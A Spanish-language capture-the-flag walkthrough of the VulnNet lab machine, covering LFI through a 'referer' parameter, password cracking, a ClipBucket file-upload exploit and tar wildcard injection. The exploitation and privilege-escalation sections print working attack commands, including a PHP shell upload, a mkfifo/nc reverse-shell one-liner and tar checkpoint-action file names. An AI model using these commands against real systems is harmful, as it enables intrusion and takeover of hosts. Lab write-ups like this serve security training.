## Resumen

Es una maquina de dificultad media en la que se trabaja el LFI, la escalada de privilegios mediante abuso de flags y explotar un file upload.

## Pasos previos

Antes de empezar con la máquina, nos pide que pongamos la ip junto con el dominio vulnnet.thm en `/etc/hosts`.

## Enumeración

Empiezo haciendo un ping a la máquina para saber su SO.

`ping -c 1 <vmip>` `64 bytes from <vmip>: icmp_seq=1 ttl=62 time=28.9 ms`

Fijándonos en este TTL podemos saber que es una máquina linux.

Sigo con nmap escaneando los puertos.

`nmap -sVC -p- --min-rate 5000 <vmip> -oG nmap`

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 ea:c9:e8:67:76:0a:3f:97:09:a7:d7:a6:63:ad:c1:2c (RSA)
|   256 0f:c8:f6:d3:8e:4c:ea:67:47:68:84:dc:1c:2b:2e:34 (ECDSA)
|_  256 05:53:99:fc:98:10:b5:c3:68:00:6c:29:41:da:a5:c9 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: VulnNet
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Puertos abiertos: `22/ssh` y `80/Apache`. Como por ahora no disponemos de credenciales, empiezo por el Apache.

## Análisis puerto 80

Empiezo analizando y buscando algo interesante.

![Web1](<Imagenes/Web1.png>)

Es una web bastante sencilla en la que puedes poner tu gmail para suscribirte a la newsletter. Tiene una función de logearse, pero la de registrarse no funciona.

En el código fuente veo 2 scripts js que parecen interesantes y al deobfuscarlos conseguimos esto.

![Codigofuente1](<Imagenes/Codigofuente1.png>)

En uno vemos un parámetro interesante:

`http://vulnnet.thm/index.php?referer=`

En el otro veo un subdominio nuevo.

`http://broadcast.vulnnet.thm`

Al probar el subdominio me salta la autenticación de apache así que por el momento lo dejo de lado.

Antes de intentar explotar el posible LFI en el parámetro empiezo con gobuster para escanear subdirectorios por si me he dejado algo.

`gobuster dir -u http://vulnnet.thm -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```
[+] Url:                     http://vulnnet.thm
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
img                  (Status: 301) [Size: 308] [--> http://vulnnet.thm/img/]
css                  (Status: 301) [Size: 308] [--> http://vulnnet.thm/css/]
js                   (Status: 301) [Size: 307] [--> http://vulnnet.thm/js/]
fonts                (Status: 301) [Size: 310] [--> http://vulnnet.thm/fonts/]
server-status        (Status: 403) [Size: 276]
```

Al ver los subdirectorios no encuentro nada interesante así que prosigo con la enumeración.

Ya que encontramos un subdominio, empiezo con la enumeración de subdominios con ffuf.

`ffuf -u http://vulnnet.thm -H "Host: FUZZ.vulnnet.thm" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt`

```

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://vulnnet.thm
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.vulnnet.thm
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
________________________________________________

broadcast               [Status: 401, Size: 468, Words: 42, Lines: 15, Duration: 28ms]
:: Progress: [19966/19966] :: Job [1/1] :: 1515 req/sec :: Duration: [0:00:14] :: Errors: 0 ::

```

Solo encuentra el subdominio ya encontrado antes, `broadcast`, así que procedo a intentar explotar el parámetro `referer`.

## Explotación

Empiezo mandando con Burpsuite una petición con el `referer` apuntando a `/etc/passwd` para confirmar el LFI.

![BurpSuite1](<Imagenes/BurpSuite1.png>)

Una vez confirmado el LFI, sigo usando el mismo parámetro `referer` para intentar leer archivos típicos de la configuración de Apache hasta dar con el fichero de credenciales.

![BurpSuite2](<Imagenes/BurpSuite2.png>)

En el virtualhost de `broadcast.vulnnet.thm` vemos que la autenticación usa el fichero `/etc/apache2/.htpasswd`. Pongo el `referer` apuntando a `/etc/apache2/.htpasswd` y consigo leer el archivo con las credenciales:

![BurpSuite3](<Imagenes/BurpSuite3.png>)

Con esto tenemos un usuario y una contraseña hasheada:

`developers:$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0`

Intento crackear la contraseña con hashcat:

`hashcat -m 1600 '$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0' /usr/share/wordlists/rockyou.txt`

Después de un rato conseguimos la contraseña:

`$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0:9972761drmfsls`

Con esto intento acceder al subdominio broadcast encontrado antes.

Consiguiendo acceso a ClipBucket.

![Web2](<Imagenes/Web2.png>)

Podemos ver la versión, que en este caso es la 4.0, así que la busco en `searchsploit`.

`searchsploit ClipBucket 4.0` `ClipBucket < 4.0.0 - Release 4902 - Command Injection / File Upload / SQL Injection | php/webapps/44250.txt`

De las tres vías que aparecen me decanto por el file upload, que es la que mejor pinta tiene para conseguir ejecución de código, así que la pruebo.

```
curl -u developers:9972761drmfsls -F "file=@shell.php" -F "plupload=1" -F "name=anyname.php" "http://broadcast.vulnnet.thm/actions/beats_uploader.php"
creating file{"success":"yes","file_name":"1797171346c2cb3c","extension":"php","file_directory":"CB_BEATS_UPLOAD_DIR"} 
```

(La revshell usada es la de pentestmonkey en php)

Una vez subida, nos da el nombre del archivo y lo podremos encontrar en `http://broadcast.vulnnet.thm/actions/CB_BEATS_UPLOAD_DIR/`.

Antes de ejecutarlo pongo el listener:

`nc -lvnp 4444`

Consiguiendo el acceso inicial como `www-data`.

Empezamos estabilizando la shell.

```
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

## Escalada de privilegios

Al buscar vectores para escalar privilegios veo que hay un script que se ejecuta como root en el crontab.

`cat /etc/crontab`

```
# m h dom mon dow user  command
*/2   * * * *   root    /var/opt/backupsrv.sh
```

Al ver el contenido del script veo que se puede escalar privilegios usando `tar wildcard injection`, ya que hace la copia de `/home/server-management/Documents`, carpeta a la que no tenemos acceso.

Al seguir viendo el script, veo dónde se guardan las backups, que es en `/var/backups`, y al entrar veo una clave ssh cuyo dueño es el usuario `server-management`.

`-rw-rw-r-- 1 server-management server-management 1484 Jan 24 2021 ssh-backup.tar.gz`

Empiezo levantando un servidor python en la máquina víctima para poder pasar la key.

`python3 -m http.server 8000`

Luego desde la máquina atacante lo descargo.

`wget http://vulnnet.thm:8000/ssh-backup.tar.gz`

Después de descomprimirlo lo intento usar, pero me pide passphrase, así que intento crackearla con John.

`ssh2john id_rsa > hash` `john --wordlist=/usr/share/wordlists/rockyou.txt hash`

Después de un rato conseguimos la passphrase.

`oneTWO3gOyac (id_rsa)`

Iniciamos sesión como `server-management`.

`ssh -i id_rsa server-management@vulnnet.thm`

Conseguimos la user flag:

```
cat user.txt 
THM{907e420d979d8e2992********}
```

Ahora que podemos acceder a la carpeta a la que antes no teníamos acceso, puedo usar `tar wildcard injection` para conseguir acceso como root.

El script es vulnerable ya que tiene estas líneas:

```
backup_files="*"
tar czf $dest/$archive_file $backup_files
```

Funciona porque, al expandir el `*`, la shell pasa a `tar` todos los nombres de archivo del directorio como argumentos antes de ejecutar el comando. Como tenemos permisos de escritura ahí, podemos crear archivos con nombres que coinciden con flags de `tar`, al expandirse el wildcard, `tar` los interpreta como opciones en vez de como nombres de archivo, y así conseguimos que ejecute un script con nuestra revshell.

Empiezo poniendo el listener:

`nc -lnvp 4444`

Sigo creando la revshell y los archivos con los nombres del wildcard:

```
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <vmip> 443 >/tmp/f" > shell.sh
echo "" > -- "--checkpoint-action=exec=sh shell.sh"
echo "" > -- "--checkpoint=1"
```

Y después de un rato conseguimos acceso como root y podemos leer la última flag en `/root`.

```
cat root.txt
THM{220b671dd8adc301b3******}
```

Y así, doy por terminada la máquina.

## Flujo de ataque

1. **Enumeración:** Se encuentran los puertos `22/ssh` y `80/Apache` vía nmap.
2. **Análisis puerto 80:** Gracias a unos scripts js se encuentra un parámetro `referer` para explotar el LFI y el subdominio `broadcast`, protegido por autenticación.
3. **Explotación:** Se explota el LFI y se consiguen credenciales (un usuario y una contraseña hasheada que crackeamos con hashcat) para el subdominio `broadcast`. Al acceder se ve que es un `ClipBucket 4.0`. Al buscar la versión en searchsploit se ve que es vulnerable al file upload, que explotamos consiguiendo el acceso inicial como `www-data`.
4. **Escalada de privilegios:** Se consigue escalar de `www-data` a `server-management` con una key encontrada y crackeada con `johntheripper`. Se consigue la escalada de `server-management` a `root` explotando `tar wildcard injection`.